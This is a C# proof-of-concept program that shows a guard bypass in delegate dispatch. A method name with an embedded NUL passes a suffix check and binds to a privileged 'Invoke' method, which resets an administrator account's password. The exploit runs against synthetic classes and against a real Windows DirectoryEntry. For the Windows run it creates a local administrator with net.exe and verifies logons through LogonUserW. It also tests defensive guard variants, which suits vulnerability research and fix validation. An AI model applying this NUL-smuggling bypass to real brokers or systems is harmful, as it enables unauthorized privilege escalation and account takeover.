using System.ComponentModel;
using System.DirectoryServices;
using System.Diagnostics;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Runtime.Versioning;
using System.Security.Principal;

namespace EopL984;

public delegate object? TenantHandlerDelegate(string operation, object?[]? args);

public enum GuardKind
{
    Suffix,
    SuffixNoNul,
    ExactAllowlist,
    GetMethodPrecheck,
}

public sealed class DispatchOutcome
{
    public bool GuardPassed;
    public bool Bound;
    public bool Invoked;
    public string BoundMethod = "";
    public string BoundDeclaringType = "";
    public string Guard = "";
    public string Result = "";
    public string Error = "";
}

public static class Broker
{
    public static DispatchOutcome DispatchInstance(object target, string methodName, GuardKind guard, string operation, object?[] args)
    {
        var outcome = new DispatchOutcome { Guard = guard.ToString() };
        bool suffixOkay = methodName.EndsWith("TenantHandler", StringComparison.Ordinal);
        bool guardPassed = guard switch
        {
            GuardKind.Suffix => suffixOkay,
            GuardKind.SuffixNoNul => suffixOkay && !methodName.Contains('\0'),
            GuardKind.ExactAllowlist => methodName == "SafeTenantHandler",
            GuardKind.GetMethodPrecheck => suffixOkay && target.GetType().GetMethod(
                methodName, BindingFlags.Instance | BindingFlags.Public | BindingFlags.NonPublic) is not null,
            _ => false,
        };
        outcome.GuardPassed = guardPassed;
        if (!guardPassed)
        {
            return outcome;
        }

        try
        {
            var del = (TenantHandlerDelegate)Delegate.CreateDelegate(typeof(TenantHandlerDelegate), target, methodName);
            outcome.Bound = true;
            outcome.BoundMethod = del.Method.Name;
            outcome.BoundDeclaringType = del.Method.DeclaringType?.FullName ?? "";
            object? result = del.DynamicInvoke(operation, args);
            outcome.Invoked = true;
            outcome.Result = result?.ToString() ?? "<null>";
        }
        catch (Exception ex)
        {
            outcome.Error = ex.GetType().Name + ":" + ex.Message.Replace("\r", " ").Replace("\n", " ");
        }
        return outcome;
    }

    public static DispatchOutcome DispatchStatic(Type targetType, string methodName, GuardKind guard, string operation, object?[] args)
    {
        var outcome = new DispatchOutcome { Guard = guard.ToString() };
        bool suffixOkay = methodName.EndsWith("TenantHandler", StringComparison.Ordinal);
        bool guardPassed = guard switch
        {
            GuardKind.Suffix => suffixOkay,
            GuardKind.SuffixNoNul => suffixOkay && !methodName.Contains('\0'),
            GuardKind.ExactAllowlist => methodName == "SafeTenantHandler",
            GuardKind.GetMethodPrecheck => suffixOkay && targetType.GetMethod(
                methodName, BindingFlags.Static | BindingFlags.Public | BindingFlags.NonPublic) is not null,
            _ => false,
        };
        outcome.GuardPassed = guardPassed;
        if (!guardPassed)
        {
            return outcome;
        }

        try
        {
            var del = (TenantHandlerDelegate)Delegate.CreateDelegate(typeof(TenantHandlerDelegate), targetType, methodName);
            outcome.Bound = true;
            outcome.BoundMethod = del.Method.Name;
            outcome.BoundDeclaringType = del.Method.DeclaringType?.FullName ?? "";
            object? result = del.DynamicInvoke(operation, args);
            outcome.Invoked = true;
            outcome.Result = result?.ToString() ?? "<null>";
        }
        catch (Exception ex)
        {
            outcome.Error = ex.GetType().Name + ":" + ex.Message.Replace("\r", " ").Replace("\n", " ");
        }
        return outcome;
    }
}

public class SyntheticPrivilegedBase
{
    public static string AdminPassword = "initial";
    public object? Invoke(string operation, params object?[]? args)
    {
        if (operation == "SetPassword")
        {
            AdminPassword = (string)args![0]!;
            return "ADMIN_PASSWORD_CHANGED";
        }
        return "INVOKE_OTHER";
    }
}

public sealed class SyntheticHandlerHost : SyntheticPrivilegedBase
{
    public object? SafeTenantHandler(string operation, object?[]? args) => "SAFE_TENANT_HANDLER";
}

public static class SyntheticStaticHost
{
    public static string AdminPassword = "initial";
    public static object? SafeTenantHandler(string operation, object?[]? args) => "SAFE_TENANT_HANDLER";
    public static object? Invoke(string operation, params object?[]? args)
    {
        if (operation == "SetPassword")
        {
            AdminPassword = (string)args![0]!;
            return "ADMIN_PASSWORD_CHANGED";
        }
        return "INVOKE_OTHER";
    }
}

[SupportedOSPlatform("windows")]
public sealed class TenantDirectoryEntry : DirectoryEntry
{
    public TenantDirectoryEntry(string path) : base(path) { }
    public object? SafeTenantHandler(string operation, object?[]? args) => "SAFE_TENANT_HANDLER";
}

public static class Program
{
    private static int _failures;

    private static void Check(string label, bool ok)
    {
        if (!ok) _failures++;
        Console.WriteLine($"{label}={(ok ? "PASS" : "FAIL")}");
    }

    private static string NewPassword(string tag)
    {
        // net.exe accepts up to 14 characters on this runner; keep every synthetic password within that.
        string suffix = Guid.NewGuid().ToString("N").Substring(0, 4);
        return $"Eop!{tag}{suffix}a1";
    }

    public static async Task<int> Main(string[] args)
    {
        Console.WriteLine($"RUNTIME={Environment.Version}");
        Console.WriteLine($"FRAMEWORK={RuntimeInformation.FrameworkDescription}");
        Console.WriteLine($"OS={RuntimeInformation.OSDescription}");
        Console.WriteLine($"IDENTITY={(OperatingSystem.IsWindows() ? WindowsIdentity.GetCurrent().Name : Environment.UserName)}");
        Console.WriteLine($"MODE={(args.Length > 0 ? args[0] : "all")}");

        int failures = 0;
        if (args.Length == 0 || args[0] == "--all" || args[0] == "--synthetic")
        {
            failures += RunSynthetic("INSTANCE", instance: true, rounds: 20);
            failures += RunSynthetic("STATIC", instance: false, rounds: 20);
        }

        if (OperatingSystem.IsWindows() && (args.Length == 0 || args[0] == "--all" || args[0] == "--admin"))
        {
            failures += RunWindowsAdmin(rounds: 20);
        }

        Console.WriteLine($"FAILURES={failures}");
        await Task.CompletedTask;
        return failures == 0 ? 0 : 1;
    }

    private static int RunSynthetic(string mode, bool instance, int rounds)
    {
        Console.WriteLine($"=== SYNTHETIC_{mode} ===");
        int failures = 0;
        var host = new SyntheticHandlerHost();
        string typeName = instance ? typeof(SyntheticHandlerHost).FullName! : typeof(SyntheticStaticHost).FullName!;
        const string attackName = "Invoke\u0000TenantHandler";

        MethodInfo? managedLookup = instance
            ? typeof(SyntheticHandlerHost).GetMethod(attackName, BindingFlags.Instance | BindingFlags.Public | BindingFlags.NonPublic)
            : typeof(SyntheticStaticHost).GetMethod(attackName, BindingFlags.Static | BindingFlags.Public | BindingFlags.NonPublic);
        Console.WriteLine($"SYNTHETIC_{mode}_TYPE_GETMETHOD_NUL_NULL={(managedLookup is null)}");

        var arms = new (string Name, string MethodName, GuardKind Guard, bool IsAttack)[]
        {
            ("allowed", "SafeTenantHandler", GuardKind.Suffix, false),
            ("attack", attackName, GuardKind.Suffix, true),
            ("plain", "Invoke", GuardKind.Suffix, false),
            ("strict", attackName, GuardKind.SuffixNoNul, false),
            ("exact", attackName, GuardKind.ExactAllowlist, false),
            ("getmethod", attackName, GuardKind.GetMethodPrecheck, false),
        };

        foreach (var arm in arms)
        {
            int ok = 0;
            for (int round = 1; round <= rounds; round++)
            {
                string newPassword = NewPassword("S");
                if (instance) SyntheticPrivilegedBase.AdminPassword = "initial"; else SyntheticStaticHost.AdminPassword = "initial";
                var outcome = instance
                    ? Broker.DispatchInstance(host, arm.MethodName, arm.Guard, "SetPassword", new object?[] { newPassword })
                    : Broker.DispatchStatic(typeof(SyntheticStaticHost), arm.MethodName, arm.Guard, "SetPassword", new object?[] { newPassword });
                string currentPassword = instance ? SyntheticPrivilegedBase.AdminPassword : SyntheticStaticHost.AdminPassword;

                bool pass;
                if (arm.IsAttack)
                {
                    pass = outcome.GuardPassed && outcome.Bound && outcome.Invoked &&
                           outcome.BoundMethod == "Invoke" &&
                           outcome.BoundDeclaringType.EndsWith(instance ? "SyntheticPrivilegedBase" : "SyntheticStaticHost", StringComparison.Ordinal) &&
                           currentPassword == newPassword;
                }
                else if (arm.Name == "allowed")
                {
                    pass = outcome.GuardPassed && outcome.Bound && outcome.Invoked &&
                           outcome.BoundMethod == "SafeTenantHandler" &&
                           outcome.Result == "SAFE_TENANT_HANDLER" &&
                           currentPassword == "initial";
                }
                else
                {
                    pass = !outcome.GuardPassed && !outcome.Bound && !outcome.Invoked && currentPassword == "initial";
                }

                if (pass) ok++;
                if (round == 1)
                {
                    Console.WriteLine($"SYNTHETIC_{mode}_ARM={arm.Name} guard={outcome.GuardPassed} bound={outcome.Bound} invoked={outcome.Invoked} method={outcome.BoundMethod} declaringType={outcome.BoundDeclaringType} result={outcome.Result} error={outcome.Error}");
                }
            }

            bool armOk = ok == rounds;
            if (!armOk) failures++;
            Console.WriteLine($"SYNTHETIC_{mode}_COUNT_{arm.Name}={ok}/{rounds}");
            Console.WriteLine($"SYNTHETIC_{mode}_ARM_{arm.Name}_OK={armOk}");
            if (instance)
            {
                Console.WriteLine($"SYNTHETIC_{mode}_TARGET_TYPE={typeName}");
            }
        }
        return failures;
    }

    [SupportedOSPlatform("windows")]
    private static int RunWindowsAdmin(int rounds)
    {
        Console.WriteLine("=== WINDOWS_ADMIN ===");
        int failures = 0;
        string user = "eopl984" + Guid.NewGuid().ToString("N").Substring(0, 6);
        string entryPath = $"WinNT://{Environment.MachineName}/{user},user";
        TenantDirectoryEntry? entry = null;
        bool userCreated = false;

        try
        {
            string creationPassword = NewPassword("C");
            var addUser = RunNet("user", user, creationPassword, "/add");
            userCreated = addUser.ExitCode == 0;
            Check("WINDOWS_USER_ADD", userCreated);
            if (!userCreated)
            {
                Console.WriteLine($"WINDOWS_USER_ADD_OUTPUT={addUser.Output}");
                return failures + 1;
            }
            var addAdmin = RunNet("localgroup", "Administrators", user, "/add");
            Check("WINDOWS_USER_ADD_ADMIN", addAdmin.ExitCode == 0);
            if (addAdmin.ExitCode != 0)
            {
                Console.WriteLine($"WINDOWS_USER_ADD_ADMIN_OUTPUT={addAdmin.Output}");
                return failures + 1;
            }
            Console.WriteLine($"WINDOWS_SYNTHETIC_USER={user}");

            entry = new TenantDirectoryEntry(entryPath);
            Console.WriteLine($"WINDOWS_TARGET_PATH={entryPath} NAME={entry.Name} TYPE={entry.GetType().FullName}");

            const string attackName = "Invoke\u0000TenantHandler";
            MethodInfo? managedLookup = typeof(TenantDirectoryEntry).GetMethod(attackName, BindingFlags.Instance | BindingFlags.Public | BindingFlags.NonPublic);
            Console.WriteLine($"WINDOWS_TYPE_GETMETHOD_NUL_NULL={(managedLookup is null)}");

            var arms = new (string Name, string MethodName, GuardKind Guard, bool IsAttack)[]
            {
                ("allowed", "SafeTenantHandler", GuardKind.Suffix, false),
                ("attack", attackName, GuardKind.Suffix, true),
                ("plain", "Invoke", GuardKind.Suffix, false),
                ("strict", attackName, GuardKind.SuffixNoNul, false),
                ("exact", attackName, GuardKind.ExactAllowlist, false),
                ("getmethod", attackName, GuardKind.GetMethodPrecheck, false),
            };

            bool printedInitialAdmin = false;
            foreach (var arm in arms)
            {
                int ok = 0;
                for (int round = 1; round <= rounds; round++)
                {
                    string initialPassword = NewPassword("I");
                    string newPassword = NewPassword("N");
                    SetDirectPassword(entry, initialPassword);
                    bool initialWorks = TryLogonEventually(user, initialPassword, out bool initialIsAdmin);
                    if (!initialWorks)
                    {
                        Console.WriteLine($"WINDOWS_PRECHECK_FAILED arm={arm.Name} round={round} initialWorks={initialWorks} initialIsAdmin={initialIsAdmin}");
                        failures++;
                        continue;
                    }
                    if (!printedInitialAdmin)
                    {
                        Console.WriteLine($"WINDOWS_INITIAL_LOGON_IS_ADMIN={initialIsAdmin}");
                        printedInitialAdmin = true;
                    }

                    var outcome = Broker.DispatchInstance(entry, arm.MethodName, arm.Guard, "SetPassword", new object?[] { newPassword });
                    bool oldWorks = TryLogon(user, initialPassword, out _);
                    bool newWorks = false;
                    bool newIsAdmin = false;
                    if (arm.IsAttack)
                    {
                        newWorks = TryLogonEventually(user, newPassword, out newIsAdmin);
                    }

                    bool pass;
                    if (arm.IsAttack)
                    {
                        pass = outcome.GuardPassed && outcome.Bound && outcome.Invoked &&
                               outcome.BoundMethod == "Invoke" &&
                               outcome.BoundDeclaringType.Contains("DirectoryEntry", StringComparison.Ordinal) &&
                               newWorks && !oldWorks;
                    }
                    else if (arm.Name == "allowed")
                    {
                        pass = outcome.GuardPassed && outcome.Bound && outcome.Invoked &&
                               outcome.BoundMethod == "SafeTenantHandler" &&
                               outcome.Result == "SAFE_TENANT_HANDLER" &&
                               oldWorks;
                    }
                    else
                    {
                        pass = !outcome.GuardPassed && !outcome.Bound && !outcome.Invoked &&
                               oldWorks;
                    }

                    if (pass) ok++;
                    if (round == 1)
                    {
                        Console.WriteLine($"WINDOWS_ARM={arm.Name} guard={outcome.GuardPassed} bound={outcome.Bound} invoked={outcome.Invoked} method={outcome.BoundMethod} declaringType={outcome.BoundDeclaringType} result={outcome.Result} oldWorks={oldWorks} newWorks={newWorks} newIsAdmin={newIsAdmin} error={outcome.Error}");
                    }
                }

                bool armOk = ok == rounds;
                if (!armOk) failures++;
                Console.WriteLine($"WINDOWS_COUNT_{arm.Name}={ok}/{rounds}");
                Console.WriteLine($"WINDOWS_ARM_{arm.Name}_OK={armOk}");
            }
        }
        catch (Exception ex)
        {
            Console.WriteLine("WINDOWS_ADMIN_FATAL=" + ex.GetType().Name + ":" + ex.Message.Replace("\r", " ").Replace("\n", " "));
            failures++;
        }
        finally
        {
            try { entry?.Dispose(); } catch { }
            if (userCreated)
            {
                var del = RunNet("user", user, "/delete");
                Console.WriteLine($"WINDOWS_USER_DELETE_RC={del.ExitCode}");
            }
        }
        return failures;
    }

    [SupportedOSPlatform("windows")]
    private static void SetDirectPassword(TenantDirectoryEntry entry, string password)
    {
        entry.Invoke("SetPassword", new object?[] { password });
    }

    private static (int ExitCode, string Output) RunNet(params string[] args)
    {
        var psi = new ProcessStartInfo("net.exe")
        {
            RedirectStandardOutput = true,
            RedirectStandardError = true,
            UseShellExecute = false,
            CreateNoWindow = true,
        };
        foreach (string a in args) psi.ArgumentList.Add(a);
        using var p = Process.Start(psi)!;
        string so = p.StandardOutput.ReadToEnd();
        string se = p.StandardError.ReadToEnd();
        p.WaitForExit();
        return (p.ExitCode, (so + " " + se).Trim());
    }

    [DllImport("advapi32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
    private static extern bool LogonUserW(string lpszUsername, string? lpszDomain, string lpszPassword, int dwLogonType, int dwLogonProvider, out IntPtr phToken);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool CloseHandle(IntPtr hObject);

    [SupportedOSPlatform("windows")]
    private static bool TryLogonEventually(string user, string password, out bool isAdmin, int attempts = 6)
    {
        isAdmin = false;
        for (int attempt = 0; attempt < attempts; attempt++)
        {
            if (TryLogon(user, password, out isAdmin))
            {
                return true;
            }
            Thread.Sleep(150);
        }
        return false;
    }

    [SupportedOSPlatform("windows")]
    private static bool TryLogon(string user, string password, out bool isAdmin)
    {
        isAdmin = false;
        if (!LogonUserW(user, Environment.MachineName, password, 2, 0, out IntPtr token))
        {
            return false;
        }
        try
        {
            using var identity = new WindowsIdentity(token);
            isAdmin = new WindowsPrincipal(identity).IsInRole(WindowsBuiltInRole.Administrator);
            return true;
        }
        catch
        {
            return false;
        }
        finally
        {
            CloseHandle(token);
        }
    }
}
